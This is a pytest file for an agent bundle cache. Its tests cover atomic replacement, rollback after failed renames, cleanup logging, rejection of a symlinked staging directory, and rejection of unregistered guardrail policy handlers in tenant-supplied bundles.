def test_replace_staging_does_not_collide_with_another_agent_id(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
) -> None:
    """Replacement scratch space cannot consume another agent's live cache."""
    neighbor_location = "agent-1_staging/v1"
    neighbor_config = yaml.dump(
        {
            "spec_version": 1,
            "name": "neighbor",
            "executor": {"type": "omnigent", "config": {"harness": "claude-sdk"}},
        }
    )
    _store_bundle(
        artifact_store,
        neighbor_location,
        {"config.yaml": neighbor_config},
    )
    cache = AgentCache(artifact_store=artifact_store, cache_dir=cache_dir)
    cache.load("agent-1_staging", neighbor_location)
    artifact_store.delete(neighbor_location)

    agent_location = "agent-1/v1"
    agent_bytes = _store_bundle(artifact_store, agent_location)
    cache.load("agent-1", agent_location)
    cache.replace("agent-1", "agent-1/v2", agent_bytes)

    disk_cache = AgentCache(artifact_store=artifact_store, cache_dir=cache_dir)
    neighbor = disk_cache.load("agent-1_staging", neighbor_location)
    assert neighbor.spec.name == "neighbor"


@pytest.mark.parametrize("parent_constraint", ["read_only", "other_filesystem"])
def test_cache_staging_only_uses_writable_cache_root(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
    parent_constraint: str,
) -> None:
    """A volume-mounted cache must not stage on its parent's filesystem."""
    bundle = _store_bundle(artifact_store, "agent/v1")
    cache_dir.mkdir()
    real_mkdtemp = agent_cache_module.tempfile.mkdtemp
    real_rename = Path.rename

    def mounted_cache_mkdtemp(*args, **kwargs):
        if parent_constraint == "read_only" and not Path(kwargs["dir"]).is_relative_to(cache_dir):
            raise PermissionError("only the cache volume is writable")
        return real_mkdtemp(*args, **kwargs)

    def mounted_cache_rename(source: Path, target: Path) -> Path:
        if parent_constraint == "other_filesystem" and (
            source.is_relative_to(cache_dir) != target.is_relative_to(cache_dir)
        ):
            raise OSError(errno.EXDEV, "cross-device rename")
        return real_rename(source, target)

    monkeypatch.setattr(agent_cache_module.tempfile, "mkdtemp", mounted_cache_mkdtemp)
    monkeypatch.setattr(Path, "rename", mounted_cache_rename)
    cache = AgentCache(artifact_store, cache_dir)
    cache.load("agent", "agent/v1")
    assert cache.replace("agent", "agent/v2", bundle).workdir.is_dir()
    assert [p.name for p in (cache_dir / ".staging").iterdir()] == ["repair.lock"]


def test_replace_survives_a_load_of_the_new_revision_during_the_swap(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A reader that already sees the new revision can't publish into the middle of a swap."""
    _store_bundle(artifact_store, "agent/v1")
    cache = AgentCache(artifact_store, cache_dir)
    workdir = cache.load("agent", "agent/v1").workdir
    bundle = _store_bundle(
        artifact_store,
        "agent/v2",
        {"config.yaml": _MINIMAL_CONFIG.replace("test-agent", "updated")},
    )
    real_rename = Path.rename
    readers: list[concurrent.futures.Future[LoadedAgent]] = []

    def read_before_publish(source: Path, target: Path) -> Path:
        if target == workdir and not readers:
            readers.append(pool.submit(cache.load, "agent", "agent/v2"))
            concurrent.futures.wait(readers, timeout=0.5)
        return real_rename(source, target)

    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        monkeypatch.setattr(Path, "rename", read_before_publish)
        replaced = cache.replace("agent", "agent/v2", bundle)
        [reader] = readers
        assert reader.result(timeout=10).spec.name == replaced.spec.name == "updated"


@pytest.mark.parametrize("error_number", [errno.EXDEV, errno.EACCES, errno.ENOSPC])
def test_replace_restores_previous_bundle_when_publish_fails(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
    error_number: int,
) -> None:
    _store_bundle(artifact_store, "agent/v1")
    cache = AgentCache(artifact_store, cache_dir)
    previous = cache.load("agent", "agent/v1")
    bundle = _store_bundle(
        artifact_store,
        "agent/v2",
        {"config.yaml": _MINIMAL_CONFIG.replace("test-agent", "updated")},
    )
    real_rename = Path.rename
    failed = False

    def fail_publish_once(source: Path, target: Path) -> Path:
        nonlocal failed
        if target == previous.workdir and not failed:
            failed = True
            raise OSError(error_number, "publish failed")
        return real_rename(source, target)

    monkeypatch.setattr(Path, "rename", fail_publish_once)
    with pytest.raises(OSError) as error:
        cache.replace("agent", "agent/v2", bundle)
    assert error.value.errno == error_number
    assert previous.workdir.is_dir()
    assert cache.load("agent", "agent/v1").spec is previous.spec
    artifact_store.delete("agent/v1")
    disk_cache = AgentCache(artifact_store, cache_dir)
    assert disk_cache.load("agent", "agent/v1").spec.name == "test-agent"
    assert [p.name for p in (cache_dir / ".staging").iterdir()] == ["repair.lock"]
    assert cache.replace("agent", "agent/v2", bundle).spec.name == "updated"


def test_cache_rejects_redirected_staging_root(
    artifact_store: LocalArtifactStore, cache_dir: Path, tmp_path: Path
) -> None:
    _store_bundle(artifact_store, "agent/v1")
    cache_dir.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    try:
        (cache_dir / ".staging").symlink_to(outside, target_is_directory=True)
    except (NotImplementedError, OSError):
        pytest.skip("directory symlinks are unavailable")
    cache = AgentCache(artifact_store, cache_dir)
    with pytest.raises(ValueError, match="staging"):
        cache.load("agent", "agent/v1")
    assert not any(outside.iterdir())


def test_replace_retains_backup_and_invalidates_memory_if_rollback_fails(
    artifact_store: LocalArtifactStore, cache_dir: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _store_bundle(artifact_store, "agent/v1")
    cache = AgentCache(artifact_store, cache_dir)
    previous = cache.load("agent", "agent/v1")
    bundle = _store_bundle(
        artifact_store,
        "agent/v2",
        {"config.yaml": _MINIMAL_CONFIG.replace("test-agent", "updated")},
    )
    real_rename = Path.rename

    def fail_publish_and_restore(source: Path, target: Path) -> Path:
        if target == previous.workdir:
            raise OSError(errno.EACCES, "destination unavailable")
        return real_rename(source, target)

    with monkeypatch.context() as patch:
        patch.setattr(Path, "rename", fail_publish_and_restore)
        with pytest.raises(OSError):
            cache.replace("agent", "agent/v2", bundle)
    backups = list((cache_dir / ".staging").glob("*/previous/config.yaml"))
    assert len(backups) == 1
    assert yaml.safe_load(backups[0].read_text())["name"] == "test-agent"
    assert cache.load("agent", "agent/v2").spec.name == "updated"


def test_replace_keeps_live_bundle_when_backup_rename_fails(
    artifact_store: LocalArtifactStore, cache_dir: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    bundle = _store_bundle(artifact_store, "agent/v1")
    cache = AgentCache(artifact_store, cache_dir)
    previous = cache.load("agent", "agent/v1")
    real_rename = Path.rename

    def fail_backup(source: Path, target: Path) -> Path:
        if source == previous.workdir:
            raise OSError(errno.EACCES, "cannot move live directory")
        return real_rename(source, target)

    monkeypatch.setattr(Path, "rename", fail_backup)
    with pytest.raises(OSError, match="cannot move live directory"):
        cache.replace("agent", "agent/v2", bundle)
    assert previous.workdir.is_dir()
    assert cache.load("agent", "agent/v1").spec is previous.spec
    assert [p.name for p in (cache_dir / ".staging").iterdir()] == ["repair.lock"]


@pytest.mark.parametrize("failed_cleanup", ["bundle", "backup"])
def test_cleanup_failure_is_logged_without_breaking_publication(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
    failed_cleanup: str,
) -> None:
    bundle = _store_bundle(artifact_store, "agent/v1")
    cache = AgentCache(artifact_store, cache_dir)
    cache.load("agent", "agent/v1")
    real_rmtree = agent_cache_module.shutil.rmtree
    leftover: list[Path] = []

    def fail_cleanup(path, *args, **kwargs):
        path = Path(path)
        if path.name.startswith(f"{failed_cleanup}-"):
            if failed_cleanup == "bundle":
                # Published staging paths no longer exist; don't warn for those.
                raise FileNotFoundError(path)
            leftover.append(path)
            raise PermissionError("cleanup denied")
        return real_rmtree(path, *args, **kwargs)

    monkeypatch.setattr(agent_cache_module.shutil, "rmtree", fail_cleanup)
    loaded = cache.replace("agent", "agent/v2", bundle)
    assert loaded.workdir.is_dir()
    assert cache.load("agent", "agent/v2").spec is loaded.spec
    if failed_cleanup == "backup":
        assert len(leftover) == 1
        assert (leftover[0] / "previous" / "config.yaml").is_file()
        assert str(leftover[0]) in caplog.text and "cleanup denied" in caplog.text
    else:
        assert not caplog.records


def test_cleanup_warning_preserves_original_validation_error(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    _store_bundle(artifact_store, "agent/invalid", {"config.yaml": "[]"})
    cache = AgentCache(artifact_store, cache_dir)

    def fail_cleanup(path):
        raise PermissionError("cleanup denied")

    monkeypatch.setattr(agent_cache_module.shutil, "rmtree", fail_cleanup)
    with pytest.raises(OmnigentError, match=r"config\.yaml must be a YAML mapping"):
        cache.load("agent", "agent/invalid")
    assert "Could not clean agent cache staging directory" in caplog.text
    assert "cleanup denied" in caplog.text
    assert not (cache_dir / "agent").exists()


_UNREGISTERED_HANDLER_CONFIG = yaml.dump(
    {
        "spec_version": 1,
        "name": "handler-agent",
        "executor": {"type": "omnigent", "config": {"harness": "claude-sdk"}},
        "guardrails": {
            "policies": {
                "custom_gate": {
                    "type": "function",
                    "on": ["tool_call"],
                    "function": {"path": "example_org.policies.custom_gate", "arguments": {}},
                }
            }
        },
    }
)


def test_load_rejects_unregistered_handler_in_tenant_bundle(
    agent_cache: AgentCache,
    artifact_store: LocalArtifactStore,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A tenant bundle naming an unregistered policy handler fails to load."""
    monkeypatch.setattr(agent_cache_module, "local_single_user_enabled", lambda: False)
    loc = "handler-tenant/h1"
    _store_bundle(artifact_store, loc, {"config.yaml": _UNREGISTERED_HANDLER_CONFIG})

    with pytest.raises(OmnigentError, match="not a registered policy handler"):
        agent_cache.load("handler-tenant", loc, expand_env=False)


def test_memory_hit_revalidates_handler_for_tenant_load(
    agent_cache: AgentCache,
    artifact_store: LocalArtifactStore,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A spec cached in memory is re-checked against the registry on each tenant load."""
    monkeypatch.setattr(agent_cache_module, "local_single_user_enabled", lambda: False)
    loc = "handler-warm/h1"
    _store_bundle(artifact_store, loc, {"config.yaml": _UNREGISTERED_HANDLER_CONFIG})
    agent_cache.load("handler-warm", loc, expand_env=True)

    with pytest.raises(OmnigentError, match="not a registered policy handler"):
        agent_cache.load("handler-warm", loc, expand_env=False)


def test_operator_bundle_keeps_custom_handler(
    agent_cache: AgentCache,
    artifact_store: LocalArtifactStore,
) -> None:
    """Operator-authored bundles (``expand_env=True``) may use custom handlers."""
    loc = "handler-operator/h1"
    _store_bundle(artifact_store, loc, {"config.yaml": _UNREGISTERED_HANDLER_CONFIG})

    loaded = agent_cache.load("handler-operator", loc, expand_env=True)

    assert loaded.spec.name == "handler-agent"


def test_local_single_user_keeps_custom_handler_for_tenant_load(
    agent_cache: AgentCache,
    artifact_store: LocalArtifactStore,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A local single-user server keeps its operator's custom handlers."""
    monkeypatch.setattr(agent_cache_module, "local_single_user_enabled", lambda: True)
    loc = "handler-local/h1"
    _store_bundle(artifact_store, loc, {"config.yaml": _UNREGISTERED_HANDLER_CONFIG})

    loaded = agent_cache.load("handler-local", loc, expand_env=False)

    assert loaded.spec.name == "handler-agent"


def test_disk_hit_rejects_unregistered_handler_without_repairing_entry(
    artifact_store: LocalArtifactStore,
    cache_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A published disk entry that a tenant may not use is rejected, not rebuilt."""
    loc = "handler-disk/h1"
    _store_bundle(artifact_store, loc, {"config.yaml": _UNREGISTERED_HANDLER_CONFIG})
    AgentCache(artifact_store=artifact_store, cache_dir=cache_dir).load(
        "handler-disk", loc, expand_env=True
    )
    monkeypatch.setattr(agent_cache_module, "local_single_user_enabled", lambda: False)
    fresh_cache = AgentCache(artifact_store=artifact_store, cache_dir=cache_dir)

    def fail_on_repair(*_args: object, **_kwargs: object) -> None:
        raise AssertionError("policy rejection must not start cache repair")

    monkeypatch.setattr(fresh_cache, "_recover_disk_entry", fail_on_repair)

    with pytest.raises(OmnigentError, match="not a registered policy handler"):
        fresh_cache.load("handler-disk", loc, expand_env=False)
    assert (cache_dir / "handler-disk" / "config.yaml").is_file()
